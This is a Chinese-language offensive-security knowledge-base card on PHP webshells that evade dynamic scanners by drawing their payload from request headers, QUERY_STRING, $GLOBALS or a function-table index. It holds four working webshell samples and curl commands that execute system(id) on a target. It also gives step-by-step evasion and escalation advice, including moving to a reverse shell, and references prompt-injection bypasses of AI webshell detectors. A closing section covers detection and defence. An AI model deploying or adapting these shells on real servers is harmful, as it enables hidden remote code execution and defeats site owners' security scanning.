---
id: web-php-rce-webshell-environment-differential-evasion
title: PHP WebShell 环境差异免杀：从 $_SERVER 排序、QUERY_STRING、$GLOBALS、内建函数索引取外部值让检测环境求值不同
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-environment-differential-evasion
tags:
- php
- webshell
- evasion
- av-bypass
- dynamic-detection
- php5
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V865
  verified_at: '2026-11-16T16:29:52+08:00'
  notes: '已对照原文4段源码与图01/02核对：sort($_SERVER)+assert($_SERVER[26])、getenv(QUERY_STRING)+preg_filter /e、$GLOBALS{GLOBALS}=pos($GLOBALS)[0]、get_defined_functions()[''internal''][809]($_POST[1]) 均逐字一致；图01 curl -H ''1: system(id);'' 回显 uid=1000(www)，图02 扫描结果“安全”。PHP5 特性约束（preg_filter /e、$GLOBALS{}、assert 字符串执行）与原文 PHP5.6.1 环境一致；样本三/四原文无执行截图，卡内已按推断表述。未设置版本，原文无产品/版本标记；无 CVE、无 sources/source_url；与库内其它 PHP WebShell 免杀卡（函数名分片/回调/迭代器等）机制不同，非同链，未复跑'
url: /docs/web/php/rce/web-php-rce-webshell-environment-differential-evasion/
draft: false
kb_aliases:
- bsrc webshell 挑战赛绕过
- asrc webshell 绕过
- webshell 动态检测绕过
- sort($_SERVER) assert
- preg_filter e QUERY_STRING
- get_defined_functions internal 809
- 检测环境与运行环境差异免杀
---

## 一句话结论

面对会“实际运算一遍再判断”的动态 WebShell 检测，可以把恶意代码藏进运行环境才有的外部输入（请求头、QUERY_STRING、`$GLOBALS`、`$_SERVER` 排序后的某个下标、函数表某个下标），使扫描器在自己的环境里求值得到无害结果，而真实请求到达时同一段代码取到恶意值并执行。

## 原理

- 检测方通常在沙箱/扫描进程里模拟执行或做数据流运算来判断文件是否为 WebShell；判定依赖“跑一遍得到的结果”。
- 如果目标代码不包含恶意字面量，而是从**外部输入**取值，且取到的值与**运行环境**强相关（HTTP 请求、`$_SERVER` 的排序位置、函数表下标等），扫描环境与真实环境的结果就会不同：扫描时取到空值/正常值 → 判安全；真实请求时取到 `system(id);` → 执行。
- 原文给出的四个样本正好覆盖四类“环境相关外部取值”：
  1. **`$_SERVER` 排序下标**：`sort($_SERVER); assert($_SERVER[26]);`。`sort()` 对 `$_SERVER` 按值排序并重建数字下标，恶意值（来自自定义请求头）落在哪个下标取决于运行环境中 `$_SERVER` 的成员数量与排序结果；扫描器里下标 26 通常不是恶意代码。
  2. **QUERY_STRING + `/e` 修饰符**：`$a = getenv("QUERY_STRING"); preg_filter('|.*|e', $a, '');`。`getenv("QUERY_STRING")` 直接返回 URL 查询串；`preg_filter` 的 `e` 修饰符把替换串当 PHP 执行。扫描文件时没有查询串 → 执行空串；真实请求 `/56.php?system(id);` → 执行 `system(id);`。
  3. **`$GLOBALS` 首元素**：`assert($GLOBALS{GLOBALS}=pos($GLOBALS)[0]);`。`pos($GLOBALS)[0]` 取全局数组第一个元素（通常就是外部请求变量）；把取到的值赋给 `$GLOBALS{GLOBALS}`（PHP 5 花括号下标）后交给 `assert` 执行。
  4. **内建函数表下标**：`$arr = get_defined_functions()['internal']; $arr[809]($_POST[1]);`。`get_defined_functions()['internal']` 返回内建函数列表；`assert` 在某个 PHP 版本中的下标固定（原文 PHP 5.6.1 为 809），而检测环境的 PHP 版本/扩展集合不同，同一下标可能指向别的函数，扫描结果自然不同；真实请求里 `$arr[809]` 是 `assert`，再以 `$_POST[1]` 为参数执行。
- 原文截图显示 `curl -H '1: system(id);' http://.../62.php` 返回 `uid=1000(www) gid=1000(www) groups=1000(www)`，另一个样本的扫描结果显示“安全”，即真实执行与检测绕过同时成立。
- 为什么平台能通过审核：扫描器的判定结果来自“它自己环境里的运算”，而代码把关键值推迟到运行时，从外部注入；这是把“检测时的值”和“利用时的值”解耦，而不是对抗具体正则特征。

## 触发条件

- 目标使用会模拟执行/动态求值的 WebShell 检测（如挑战赛/云 WAF 的文件扫描）。
- 检测环境与真实运行环境存在差异（`$_SERVER` 成员、查询串、PHP 版本/扩展列表、全局变量顺序等）。
- 攻击者可控制真实请求的查询串、请求头或 POST 数据。
- PHP 版本支持所用语法：`preg_filter` 的 `e` 修饰符与 `$GLOBALS{}` 花括号下标均为 PHP 5 特性（PHP 7 起 `e` 移除、PHP 8 移除花括号下标）；`assert` 作为代码执行函数在 PHP 7 部分版本仍可用，PHP 8 起 assert 不再执行字符串。
- `assert`/`preg_filter` 等函数未被 `disable_functions` 禁用。

## 利用步骤

1. 先确定检测方是否“动态求值”：提交含条件分支/环境依赖的探针文件，观察扫描结果是否随环境值变化。
2. 按目标 PHP 版本挑选外部取值方式：
   - 请求头/`$_SERVER`：用 `sort($_SERVER); assert($_SERVER[N]);`，通过调整请求头数量/名称命中下标 N；
   - 查询串：`getenv("QUERY_STRING")` + `preg_filter('|.*|e', ...)`；
   - 全局变量：`pos($GLOBALS)[0]`；
   - 函数表：`get_defined_functions()['internal'][N]`。
3. 先提交不含恶意值的版本确认扫描结果为“安全”，再在真实请求中用同名参数/请求头传入 `system(id);` 等代码验证执行。
4. 将命令执行扩展为反弹 shell 或文件操作；注意每次请求都要携带触发值，否则不会执行。

## PoC

```php
<?php
// 样本一：$_SERVER 排序后取下标，请求头携带 payload
sort($_SERVER);
assert($_SERVER[26]);
```

```bash
curl -s -H '1: system(id);' 'http://target/62.php'
# 回显 uid=1000(www) gid=1000(www) groups=1000(www)
```

```php
<?php
// 样本二：查询串作为外部值，preg_filter /e 执行
$a = getenv("QUERY_STRING");
preg_filter('|.*|e', $a, '');
```

```bash
curl -s 'http://target/56.php?system(id);'
```

```php
<?php
// 样本三：$GLOBALS 首元素
assert($GLOBALS{GLOBALS}=pos($GLOBALS)[0]);
```

```php
<?php
// 样本四：内建函数表下标（PHP 5.6.1 中 assert 为 809）
$arr = get_defined_functions()['internal'];
$arr[809]($_POST[1]);
```

```bash
curl -s -X POST -d '1=system(id);' 'http://target/809.php'
```

## 变体与关联

- **变化维度**：任何“运行时才能确定”的值都能充当解耦点，例如 `$_SERVER['HTTP_X_...']`、`getallheaders()`、`php://input`、`date()`/`rand()` 条件、当前工作目录、`ini_get` 返回值；核心是让扫描环境与真实环境算出不同结果。
- **函数表下标**：`get_defined_functions()['internal']` 的下标随 PHP 版本、编译选项与扩展加载顺序变化，原文仅在 PHP 5.6.1 确认 `assert` 为 809；实际利用前需在目标版本/环境中枚举确认。
- **关联**：加密 WebShell 绕过内容查杀见 [[web-generic-file-upload-encrypted-webshell-av-bypass]]；针对 AI WebShell 检测器的提示注入绕过见 [[ai-security-prompt-injection-ai-webshell-detector-comment-bypass]] 与 [[ai-security-prompt-injection-ai-webshell-detector-structural-blindspots]]；`get_defined_functions` 枚举函数名的另一用途见 [[web-php-rce-isr-randomized-function-name-recovery]]。
- **局限**：原文样本面向 2021 年 bsrc/asrc 挑战赛的 PHP 5 环境，`preg_filter` `/e` 与 `$GLOBALS{}` 在新版本 PHP 不可用，需要按目标版本改写（如 `eval($_POST[1])`、变量函数、`call_user_func`）。

## 检测与防御

- **检测原则**：不要只在“扫描器自己的环境”里求值一次就下结论；对文件做符号执行/污点分析，标记所有来自请求（header/query/body/`$_SERVER`/`$GLOBALS`）的输入，并按“输入可控 → 危险 sink”判定；在多个 PHP 版本/扩展组合下做差分执行。
- **规则侧**：检测 `assert`、`preg_filter` 带 `e`、`get_defined_functions` 下标调用、`$GLOBALS` 动态下标、`sort($_SERVER)` 等组合特征；对“外部输入直接进入执行函数”的模式提高评分。
- **运行时**：`disable_functions` 禁用 `assert`、`preg_filter` 等高危函数；使用 `open_basedir`、Suhosin、RASP 做纵深防御；对 Web 目录做文件完整性监控。
- **挑战/演练侧**：动态检测应固定与被测目标一致的运行时（PHP 版本、扩展、环境变量），否则容易得出错误的“安全”结论。
